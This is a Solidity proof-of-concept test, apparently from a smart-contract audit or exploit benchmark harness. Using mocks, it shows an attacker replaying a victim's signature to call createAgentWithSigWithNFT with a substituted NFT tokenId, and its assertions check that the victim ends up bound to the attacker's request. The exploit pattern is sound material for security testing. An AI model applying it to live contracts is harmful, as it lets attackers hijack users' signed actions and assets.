// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        bytes32 pid = keccak256("victim-project-tokenid-substitution");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://app.crestal.network";

        (bytes memory sig, address signer) = generateSignature(pid, proposal, serverURL);
        address attacker = address(0xBEEF);

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithSigWithNFT(
            pid, proposal, address(0), serverURL, sig, 2
        );

        assertEq(uint8(blueprint.nftTokenIdMap(2)), 2, "substituted tokenId not consumed");
        assertEq(uint8(blueprint.nftTokenIdMap(1)), 0, "intended tokenId unexpectedly consumed");
        assertEq(blueprint.getLatestDeploymentRequestID(signer), requestID, "victim not bound to attacker request");
        assertEq(blueprint.getLatestUserProjectID(signer), pid, "victim project not created");
    }
}
